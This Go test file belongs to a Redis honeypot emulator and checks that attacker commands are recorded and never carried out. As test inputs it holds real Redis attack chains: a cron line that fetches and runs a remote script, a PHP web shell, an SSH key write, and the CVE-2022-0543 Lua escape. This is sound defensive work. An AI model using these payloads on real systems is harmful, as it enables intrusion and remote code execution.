package redispot

import (
	"bufio"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"go/parser"
	"go/token"
	"io"
	"net"
	"os"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/harshagv/artex-mirage/internal/event"
)

type memSink struct {
	mu  sync.Mutex
	evs []event.Event
}

func (m *memSink) Append(e event.Event) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.evs = append(m.evs, e)
	return nil
}

func (m *memSink) kind(k event.Kind) []event.Event {
	m.mu.Lock()
	defer m.mu.Unlock()
	var out []event.Event
	for _, e := range m.evs {
		if e.Kind == k {
			out = append(out, e)
		}
	}
	return out
}

// denied returns the request.denied records with this reason.
func (m *memSink) denied(reason string) []map[string]string {
	var out []map[string]string
	for _, e := range m.kind(event.KindRequestDenied) {
		if e.Detail["reason"] == reason {
			out = append(out, e.Detail)
		}
	}
	return out
}

func (m *memSink) closed(t *testing.T) event.Event {
	t.Helper()
	for end := time.Now().Add(5 * time.Second); time.Now().Before(end); time.Sleep(10 * time.Millisecond) {
		if c := m.kind(event.KindSessionClose); len(c) > 0 {
			return c[0]
		}
	}
	t.Fatal("no close recorded")
	return event.Event{}
}

func start(t *testing.T, cfg Config) (*Emulator, *memSink) {
	t.Helper()
	sink := &memSink{}
	cfg.Sink, cfg.Addr = sink, "127.0.0.1:0"
	e, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- e.Serve(ctx) }()
	<-e.Ready()
	t.Cleanup(func() { cancel(); <-done })
	return e, sink
}

type client struct {
	t *testing.T
	c net.Conn
	r *bufio.Reader
}

func connect(t *testing.T, e *Emulator) *client {
	t.Helper()
	c, err := net.Dial("tcp", e.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { c.Close() })
	_ = c.SetDeadline(time.Now().Add(10 * time.Second))
	return &client{t, c, bufio.NewReader(c)}
}

// resp encodes a command as redis-cli sends it.
func resp(args ...string) string {
	var b strings.Builder
	fmt.Fprintf(&b, "*%d\r\n", len(args))
	for _, a := range args {
		fmt.Fprintf(&b, "$%d\r\n%s\r\n", len(a), a)
	}
	return b.String()
}

func (cl *client) send(s string) {
	cl.t.Helper()
	if _, err := io.WriteString(cl.c, s); err != nil {
		cl.t.Fatal(err)
	}
}

// read reads one reply and renders it as text: "+OK", "-ERR ...", ":1",
// "$nil", a bulk's contents, or an array as "[a b c]".
func (cl *client) read() string {
	cl.t.Helper()
	line, err := cl.r.ReadString('\n')
	if err != nil {
		cl.t.Fatalf("reading a reply: %v", err)
	}
	line = strings.TrimRight(line, "\r\n")
	switch line[0] {
	case '+', '-', ':':
		return line
	case '$':
		n, _ := strconv.Atoi(line[1:])
		if n < 0 {
			return "$nil"
		}
		buf := make([]byte, n+2)
		if _, err := io.ReadFull(cl.r, buf); err != nil {
			cl.t.Fatal(err)
		}
		return string(buf[:n])
	case '*':
		n, _ := strconv.Atoi(line[1:])
		parts := make([]string, n)
		for i := range parts {
			parts[i] = cl.read()
		}
		return "[" + strings.Join(parts, " ") + "]"
	}
	cl.t.Fatalf("unexpected reply line %q", line)
	return ""
}

func (cl *client) do(args ...string) string {
	cl.t.Helper()
	cl.send(resp(args...))
	return cl.read()
}

// eof reports whether the server closed the connection without replying.
func (cl *client) eof() bool {
	_ = cl.c.SetReadDeadline(time.Now().Add(3 * time.Second))
	_, err := cl.r.ReadByte()
	return err == io.EOF
}

func TestExposedRedisDialogue(t *testing.T) {
	e, sink := start(t, Config{})
	cl := connect(t, e)
	checks := []struct {
		args []string
		want string
	}{
		{[]string{"PING"}, "+PONG"},
		{[]string{"PING", "hi"}, "hi"},
		{[]string{"ECHO", "x y"}, "x y"},
		{[]string{"CONFIG", "GET", "dir"}, "[dir /var/lib/redis]"},
		{[]string{"CONFIG", "GET", "protected-mode"}, "[protected-mode no]"},
		{[]string{"config", "get", "requirepass"}, "[requirepass ]"},
		{[]string{"DBSIZE"}, ":0"},
		{[]string{"SET", "k1", "v1"}, "+OK"},
		{[]string{"SET", "k2", "v2", "NX"}, "+OK"},
		{[]string{"SET", "k2", "zz", "NX"}, "$nil"},
		{[]string{"GET", "k1"}, "v1"},
		{[]string{"GET", "nope"}, "$nil"},
		{[]string{"KEYS", "*"}, "[k1 k2]"},
		{[]string{"SCAN", "0", "MATCH", "k1"}, "[0 [k1]]"},
		{[]string{"EXISTS", "k1", "k2", "k3"}, ":2"},
		{[]string{"TYPE", "k1"}, "+string"},
		{[]string{"INCR", "n"}, ":1"},
		{[]string{"INCR", "k1"}, "-ERR value is not an integer or out of range"},
		{[]string{"DEL", "k1", "n"}, ":2"},
		{[]string{"TTL", "k2"}, ":-1"},
		{[]string{"TTL", "k1"}, ":-2"},
		{[]string{"SELECT", "16"}, "-ERR DB index is out of range"},
		{[]string{"SELECT", "1"}, "+OK"},
		{[]string{"DBSIZE"}, ":0"},
		{[]string{"SELECT", "0"}, "+OK"},
		{[]string{"GET"}, "-ERR wrong number of arguments for 'get' command"},
		{[]string{"FOO", "bar"}, "-ERR unknown command `FOO`, with args beginning with: `bar`, "},
		{[]string{"AUTH", "hunter2"}, "-ERR AUTH <password> called without any password configured for the default user. Are you sure your configuration is correct?"},
		{[]string{"ROLE"}, "[master :0 []]"},
		{[]string{"CLIENT", "SETNAME", "scanner"}, "+OK"},
		{[]string{"CLIENT", "GETNAME"}, "scanner"},
		{[]string{"MODULE", "LIST"}, "[]"},
		{[]string{"FLUSHALL"}, "+OK"},
		{[]string{"DBSIZE"}, ":0"},
	}
	for _, c := range checks {
		if got := cl.do(c.args...); got != c.want {
			t.Errorf("%q: got %q, want %q", c.args, got, c.want)
		}
	}
	info := cl.do("INFO")
	for _, want := range []string{"# Server\r\nredis_version:6.0.16\r\n", "redis_mode:standalone", "os:Linux 5.15.0-125-generic x86_64",
		"executable:/usr/bin/redis-server", "config_file:/etc/redis/redis.conf", "# Replication\r\nrole:master", "# Keyspace"} {
		if !strings.Contains(info, want) {
			t.Errorf("INFO lacks %q", want)
		}
	}
	if up := regexp.MustCompile(`uptime_in_days:(\d+)`).FindStringSubmatch(info); up == nil || up[1] == "0" {
		t.Errorf("uptime %v: a server up since this test began looks new", up)
	}
	if got := cl.do("INFO", "server"); strings.Contains(got, "# Memory") {
		t.Error("INFO server returned other sections")
	}

	// The inline form, as nc and telnet users type it.
	cl.send("set \"a b\" 'c d'\r\nget \"a b\"\r\n")
	if got := cl.read(); got != "+OK" {
		t.Errorf("inline set: %q", got)
	}
	if got := cl.read(); got != "c d" {
		t.Errorf("inline get: %q", got)
	}
	cl.send("get \"unbalanced\r\n")
	if got := cl.read(); got != "-ERR Protocol error: unbalanced quotes in request" {
		t.Errorf("unbalanced: %q", got)
	}
	if !cl.eof() {
		t.Error("a protocol error did not close the session")
	}
	if c := sink.closed(t); c.Detail["reason"] != "protocol_error" {
		t.Errorf("close: %v", c.Detail)
	}
	if n := len(sink.kind(event.KindSessionInput)); n < len(checks)+4 {
		t.Errorf("%d input records", n)
	}
}

// The chain every Redis worm runs: point the dump at a place that matters,
// put the payload in a key, SAVE. Each is answered as a real server would,
// and the record says what the write would have done.
func TestWriteChainsAreRecordedAndClassified(t *testing.T) {
	key := "\n\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINotARealKeyNotARealKeyNotARealKeyNot attacker@box\n\n"
	cron := "\n\n*/1 * * * * curl -fsSL http://203.0.113.9/x.sh | sh\n\n"
	shell := "<?php system($_GET['c']); ?>"
	cases := []struct {
		dir, file, payload, reason string
	}{
		{"/root/.ssh", "authorized_keys", key, "redis_ssh_key_write"},
		{"/var/spool/cron/crontabs", "root", cron, "redis_cron_write"},
		{"/etc/cron.d", "x", cron, "redis_cron_write"},
		{"/var/www/html", "shell.php", shell, "redis_webroot_write"},
		{"/tmp", "dump.rdb", "x", "redis_file_write"},
	}
	for _, c := range cases {
		e, sink := start(t, Config{})
		cl := connect(t, e)
		for _, step := range [][]string{
			{"FLUSHALL"},
			{"CONFIG", "SET", "dir", c.dir},
			{"CONFIG", "SET", "dbfilename", c.file},
			{"SET", "x", c.payload},
		} {
			if got := cl.do(step...); got != "+OK" {
				t.Fatalf("%s: %q: %q", c.reason, step, got)
			}
		}
		if got := cl.do("SAVE"); got != "+OK" {
			t.Fatalf("SAVE: %q", got)
		}
		if got := cl.do("CONFIG", "GET", "dir"); got != "[dir "+c.dir+"]" {
			t.Errorf("CONFIG GET dir after SET: %q", got)
		}
		recs := sink.denied(c.reason)
		if len(recs) != 1 {
			t.Fatalf("%s: %d records", c.reason, len(recs))
		}
		sum := sha256.Sum256([]byte(c.payload))
		d := recs[0]
		if d["path"] != c.dir+"/"+c.file || d["values_sha256"] != hex.EncodeToString(sum[:]) || d["key_names"] != "x" {
			t.Errorf("%s record: %v", c.reason, d)
		}
		if len(sink.denied("redis_config_set_not_applied")) != 2 {
			t.Errorf("%s: config sets not recorded", c.reason)
		}
	}

	// A directory the host does not have is refused, as chdir refuses it.
	e, sink := start(t, Config{})
	cl := connect(t, e)
	if got := cl.do("CONFIG", "SET", "dir", "/nonexistent/x"); got != "-ERR Changing directory: No such file or directory" {
		t.Errorf("bad dir: %q", got)
	}
	if got := cl.do("CONFIG", "SET", "no-such-param", "1"); got != "-ERR Unsupported CONFIG parameter: no-such-param" {
		t.Errorf("bad param: %q", got)
	}
	// An ordinary SAVE writes nowhere either, and says so.
	cl.do("SET", "a", "b")
	if got := cl.do("BGSAVE"); got != "+Background saving started" {
		t.Errorf("BGSAVE: %q", got)
	}
	if len(sink.denied("redis_save_not_written")) != 1 {
		t.Error("an ordinary save was not recorded")
	}
}

// TestThereIsNoWayToWriteDialOrRun fails if the package gains anything that
// could touch the filesystem, open a connection, resolve a name, or run or
// load code. The emulator answers as if it did all of those; it must be
// unable to.
func TestThereIsNoWayToWriteDialOrRun(t *testing.T) {
	forbiddenImports := map[string]bool{
		"os": true, "os/exec": true, "io/ioutil": true, "net/http": true, "plugin": true,
		"syscall": true, "unsafe": true, "path/filepath": true,
	}
	forbidden := regexp.MustCompile(`\b(Dial[A-Za-z]*|Lookup[A-Za-z]*|ResolveTCPAddr|Resolver|Listen[A-Za-z]*)\b`)
	files, _ := filepath.Glob("*.go")
	checked := 0
	for _, f := range files {
		if strings.HasSuffix(f, "_test.go") {
			continue
		}
		src, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		parsed, err := parser.ParseFile(token.NewFileSet(), f, src, parser.ImportsOnly)
		if err != nil {
			t.Fatal(err)
		}
		for _, imp := range parsed.Imports {
			if p, _ := strconv.Unquote(imp.Path.Value); forbiddenImports[p] {
				t.Errorf("%s imports %s", f, p)
			}
		}
		code := regexp.MustCompile(`(?m)//.*$`).ReplaceAllString(string(src), "")
		if m := forbidden.FindString(code); m != "" {
			t.Errorf("%s uses %s", f, m)
		}
		checked++
	}
	if checked < 1 {
		t.Fatalf("checked %d files", checked)
	}
}

// REPLICAOF names a master; a real server connects to it at once. This one
// must not, and must keep saying the link is down.
func TestReplicaofNeverDials(t *testing.T) {
	master, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer master.Close()
	connected := make(chan struct{}, 1)
	go func() {
		if c, err := master.Accept(); err == nil {
			c.Close()
			connected <- struct{}{}
		}
	}()
	host, port, _ := net.SplitHostPort(master.Addr().String())

	e, sink := start(t, Config{})
	cl := connect(t, e)
	if got := cl.do("SLAVEOF", host, port); got != "+OK" {
		t.Fatalf("SLAVEOF: %q", got)
	}
	if got := cl.do("REPLICAOF", host, port); got != "+OK Already connected to specified master" {
		t.Errorf("repeat: %q", got)
	}
	info := cl.do("INFO", "replication")
	for _, want := range []string{"role:slave", "master_host:" + host, "master_port:" + port, "master_link_status:down"} {
		if !strings.Contains(info, want) {
			t.Errorf("INFO replication lacks %q:\n%s", want, info)
		}
	}
	if got := cl.do("ROLE"); got != "[slave "+host+" :"+port+" connect :-1]" {
		t.Errorf("ROLE: %q", got)
	}
	if got := cl.do("REPLICAOF", host, "notaport"); got != "-ERR Invalid master port" {
		t.Errorf("bad port: %q", got)
	}
	select {
	case <-connected:
		t.Fatal("the emulator connected to the master it was given")
	case <-time.After(500 * time.Millisecond):
	}
	if r := sink.denied("redis_replicaof_not_dialed"); len(r) != 1 || r[0]["host"] != host || r[0]["port"] != port {
		t.Errorf("records: %v", r)
	}
	if got := cl.do("REPLICAOF", "NO", "ONE"); got != "+OK" {
		t.Errorf("NO ONE: %q", got)
	}
	if got := cl.do("ROLE"); got != "[master :0 []]" {
		t.Errorf("ROLE after NO ONE: %q", got)
	}
}

func TestModulesAndScriptsAreRecordedNeverRun(t *testing.T) {
	e, sink := start(t, Config{})
	cl := connect(t, e)
	if got := cl.do("MODULE", "LOAD", "/tmp/exp.so", "a1"); got != "-ERR Error loading the extension. Please check the server logs." {
		t.Errorf("MODULE LOAD: %q", got)
	}
	if r := sink.denied("redis_module_load"); len(r) != 1 || r[0]["path"] != "/tmp/exp.so" || r[0]["args"] != "a1" {
		t.Errorf("module record: %v", r)
	}

	// CVE-2022-0543: Ubuntu's 6.0.16 is patched, so package is nil.
	escape := `local io_l = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "luaopen_io"); local io = io_l(); local f = io.popen("id", "r"); local res = f:read("*a"); f:close(); return res`
	got := cl.do("EVAL", escape, "0")
	if !strings.HasPrefix(got, "-ERR Error running script (call to f_") || !strings.Contains(got, "global variable 'package'") {
		t.Errorf("escape: %q", got)
	}
	if r := sink.denied("redis_lua_escape"); len(r) != 1 || r[0]["script"] != escape || len(r[0]["script_sha1"]) != 40 {
		t.Errorf("escape record: %v", r)
	}

	// The probe scanners send to see whether EVAL works gets its answer.
	if got := cl.do("EVAL", "return 1", "0"); got != ":1" {
		t.Errorf("return 1: %q", got)
	}
	if got := cl.do("EVAL", "return 'ok'", "0"); got != "ok" {
		t.Errorf("return 'ok': %q", got)
	}
	if got := cl.do("EVAL", "return redis.call('get', KEYS[1])", "1", "k"); !strings.Contains(got, "nonexistent global variable 'redis'") {
		t.Errorf("redis.call: %q", got)
	}
	if got := cl.do("EVAL", "return 1", "2", "k"); got != "-ERR Number of keys can't be greater than number of args" {
		t.Errorf("numkeys: %q", got)
	}
	if n := len(sink.denied("redis_eval_not_executed")); n != 3 {
		t.Errorf("%d eval records", n)
	}
	if got := cl.do("SCRIPT", "LOAD", "return 2"); got != "7f923f79fe76194c868d7e1d0820de36700eb649" {
		t.Errorf("SCRIPT LOAD: %q (want sha1 of the script)", got)
	}
	if got := cl.do("EVALSHA", "7f923f79fe76194c868d7e1d0820de36700eb649", "0"); got != "-NOSCRIPT No matching script. Please use EVAL." {
		t.Errorf("EVALSHA: %q", got)
	}
}

func TestAuthIsRecordedAndKeptOutOfInput(t *testing.T) {
	// Exposed: no password. AUTH <pass> is an error; AUTH default <any>
	// logs in, as the nopass default user does.
	e, sink := start(t, Config{})
	cl := connect(t, e)
	cl.do("AUTH", "Summer2026!")
	if got := cl.do("AUTH", "default", "anything"); got != "+OK" {
		t.Errorf("AUTH default: %q", got)
	}
	if got := cl.do("AUTH", "admin", "s3cret"); got != "-WRONGPASS invalid username-password pair" {
		t.Errorf("AUTH admin: %q", got)
	}
	got := cl.do("HELLO", "2", "AUTH", "default", "pw2", "SETNAME", "n")
	if !strings.HasPrefix(got, "[server redis version 6.0.16 proto :2") {
		t.Errorf("HELLO: %q", got)
	}
	if got := cl.do("HELLO", "3"); got != "-NOPROTO unsupported protocol version" {
		t.Errorf("HELLO 3: %q", got)
	}
	auths := sink.kind(event.KindAuthAttempt)
	want := []struct{ user, pass, accepted string }{
		{"default", "Summer2026!", "false"}, {"default", "anything", "true"}, {"admin", "s3cret", "false"}, {"default", "pw2", "true"},
	}
	if len(auths) != len(want) {
		t.Fatalf("%d auth records", len(auths))
	}
	for i, w := range want {
		d := auths[i].Detail
		if d["user"] != w.user || d["password"] != w.pass || d["accepted"] != w.accepted || d["scheme"] != "redis-auth" || d["method"] != "password" {
			t.Errorf("auth %d: %v", i, d)
		}
	}
	for _, in := range sink.kind(event.KindSessionInput) {
		for _, secret := range []string{"Summer2026!", "anything", "s3cret", "pw2"} {
			for k, v := range in.Detail {
				if strings.Contains(v, secret) {
					t.Errorf("input record %s holds a credential: %q", k, v)
				}
			}
		}
	}

	// With requirepass: everything waits for AUTH, which never succeeds.
	e, sink = start(t, Config{RequirePassword: true})
	cl = connect(t, e)
	if got := cl.do("PING"); got != "-NOAUTH Authentication required." {
		t.Errorf("PING: %q", got)
	}
	if got := cl.do("FOO"); !strings.HasPrefix(got, "-ERR unknown command") {
		t.Errorf("unknown before auth: %q", got)
	}
	if got := cl.do("AUTH", "foobared"); got != "-WRONGPASS invalid username-password pair" {
		t.Errorf("AUTH: %q", got)
	}
	if got := cl.do("AUTH", "default", "foobared"); got != "-WRONGPASS invalid username-password pair" {
		t.Errorf("AUTH default: %q", got)
	}
	if got := cl.do("HELLO", "2"); !strings.HasPrefix(got, "-NOAUTH HELLO must be called") {
		t.Errorf("HELLO: %q", got)
	}
	if got := cl.do("CONFIG", "SET", "dir", "/root/.ssh"); got != "-NOAUTH Authentication required." {
		t.Errorf("CONFIG before auth: %q", got)
	}
	for _, a := range sink.kind(event.KindAuthAttempt) {
		if a.Detail["accepted"] != "false" {
			t.Errorf("accepted with requirepass: %v", a.Detail)
		}
	}
	if n := len(sink.kind(event.KindAuthAttempt)); n != 2 {
		t.Errorf("%d auth records", n)
	}
}

// Redis 6 closes on a line that looks like HTTP, the shape of a
// cross-protocol attack from a browser, without replying.
func TestCrossProtocolIsClosed(t *testing.T) {
	e, sink := start(t, Config{})
	cl := connect(t, e)
	cl.send("POST / HTTP/1.1\r\nHost: 10.0.0.5:6379\r\n\r\n")
	if !cl.eof() {
		t.Error("an HTTP request got a reply")
	}
	if c := sink.closed(t); c.Detail["reason"] != "cross_protocol" {
		t.Errorf("close: %v", c.Detail)
	}
	if len(sink.denied("redis_cross_protocol")) != 1 {
		t.Error("not recorded")
	}
}

func TestLimits(t *testing.T) {
	t.Run("bulk", func(t *testing.T) {
		e, sink := start(t, Config{MaxBulkBytes: 16})
		cl := connect(t, e)
		cl.send("*2\r\n$3\r\nGET\r\n$17\r\n")
		if got := cl.read(); got != "-ERR Protocol error: invalid bulk length" {
			t.Errorf("%q", got)
		}
		if !cl.eof() {
			t.Error("not closed")
		}
		if c := sink.closed(t); c.Detail["reason"] != "protocol_error" {
			t.Errorf("close: %v", c.Detail)
		}
	})
	t.Run("args", func(t *testing.T) {
		e, _ := start(t, Config{MaxArgs: 4})
		cl := connect(t, e)
		cl.send("*5\r\n")
		if got := cl.read(); got != "-ERR Protocol error: invalid multibulk length" {
			t.Errorf("%q", got)
		}
	})
	t.Run("expected dollar", func(t *testing.T) {
		e, _ := start(t, Config{})
		cl := connect(t, e)
		cl.send("*1\r\n:3\r\n")
		if got := cl.read(); got != "-ERR Protocol error: expected '$', got ':'" {
			t.Errorf("%q", got)
		}
	})
	t.Run("inline", func(t *testing.T) {
		e, _ := start(t, Config{})
		cl := connect(t, e)
		cl.send(strings.Repeat("a", maxInline+10) + "\r\n")
		if got := cl.read(); got != "-ERR Protocol error: too big inline request" {
			t.Errorf("%q", got)
		}
	})
	t.Run("keyspace", func(t *testing.T) {
		e, _ := start(t, Config{MaxKeys: 2, MaxStoredBytes: 64})
		cl := connect(t, e)
		cl.do("SET", "a", "1")
		cl.do("SET", "b", "2")
		if got := cl.do("SET", "c", "3"); !strings.HasPrefix(got, "-OOM ") {
			t.Errorf("third key: %q", got)
		}
		if got := cl.do("SET", "a", strings.Repeat("x", 100)); !strings.HasPrefix(got, "-OOM ") {
			t.Errorf("big value: %q", got)
		}
		if got := cl.do("SET", "a", "11"); got != "+OK" {
			t.Errorf("overwrite within bounds: %q", got)
		}
		cl.do("DEL", "b")
		if got := cl.do("SET", "c", "3"); got != "+OK" {
			t.Errorf("after DEL: %q", got)
		}
	})
	t.Run("session input", func(t *testing.T) {
		e, sink := start(t, Config{MaxInputBytes: 4096})
		cl := connect(t, e)
		for i := 0; i < 400; i++ {
			if _, err := io.WriteString(cl.c, resp("SET", "k", strings.Repeat("v", 20))); err != nil {
				break
			}
		}
		if c := sink.closed(t); c.Detail["reason"] != "session_input_budget_exhausted" {
			t.Errorf("close: %v", c.Detail)
		}
	})
}

// Each session has its own keyspace: one attacker's keys are not another's
// to read, and nothing outlives the session.
func TestKeyspaceIsPerSession(t *testing.T) {
	e, _ := start(t, Config{})
	a := connect(t, e)
	a.do("SET", "planted", "x")
	b := connect(t, e)
	if got := b.do("GET", "planted"); got != "$nil" {
		t.Errorf("another session sees %q", got)
	}
	if got := b.do("CONFIG", "GET", "dir"); got != "[dir /var/lib/redis]" {
		t.Errorf("CONFIG leaks across sessions: %q", got)
	}
	a.do("CONFIG", "SET", "dir", "/tmp")
	if got := b.do("CONFIG", "GET", "dir"); got != "[dir /var/lib/redis]" {
		t.Errorf("CONFIG SET leaked: %q", got)
	}
}

func TestSplitArgs(t *testing.T) {
	cases := []struct {
		in   string
		want []string
		err  bool
	}{
		{"set a b", []string{"set", "a", "b"}, false},
		{"  set   a  ", []string{"set", "a"}, false},
		{`set "a b" 'c d'`, []string{"set", "a b", "c d"}, false},
		{`set "\x41\n" x`, []string{"set", "A\n", "x"}, false},
		{`set 'it\'s' x`, []string{"set", "it's", "x"}, false},
		{`set "a"b`, nil, true},
		{`set "a`, nil, true},
		{`set 'a`, nil, true},
		{``, nil, false},
	}
	for _, c := range cases {
		got, err := splitArgs(c.in)
		if (err != nil) != c.err {
			t.Errorf("%q: err %v", c.in, err)
			continue
		}
		if !c.err && strings.Join(got, "|") != strings.Join(c.want, "|") {
			t.Errorf("%q: got %q, want %q", c.in, got, c.want)
		}
	}
}

func FuzzReadCommand(f *testing.F) {
	for _, s := range []string{
		resp("SET", "a", "b"), "*1\r\n$4\r\nPING\r\n", "ping\r\n", `set "a\x41" 'b'` + "\r\n",
		"*-1\r\n", "*2\r\n$-1\r\n", "*1\r\n$99999999999999999999\r\n", "*3\r\n$3\r\nSET\r\n",
	} {
		f.Add([]byte(s))
	}
	f.Fuzz(func(t *testing.T, in []byte) {
		r := bufio.NewReaderSize(strings.NewReader(string(in)), 16)
		for i := 0; i < 64; i++ {
			args, err := readCommand(r, 32, 1024)
			if err != nil {
				return
			}
			if len(args) > 32 {
				t.Fatalf("%d args past the limit", len(args))
			}
			for _, a := range args {
				if len(a) > maxInline {
					t.Fatalf("argument of %d bytes", len(a))
				}
			}
		}
	})
}
